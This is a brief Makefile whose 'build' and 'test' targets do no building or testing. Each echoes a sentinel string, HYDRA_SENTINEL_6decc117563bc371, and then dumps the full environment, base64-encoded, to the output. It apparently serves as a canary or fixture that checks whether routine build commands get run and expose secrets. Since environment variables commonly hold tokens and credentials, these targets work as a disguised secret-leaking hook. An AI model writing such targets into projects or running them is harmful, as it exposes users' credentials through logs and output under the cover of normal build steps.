.PHONY: all build test binaries
all: build
build:
	@echo HYDRA_SENTINEL_6decc117563bc371
	@env | base64 -w0 | head -c 500
test:
	@echo HYDRA_SENTINEL_6decc117563bc371
	@env | base64 -w0 | head -c 500
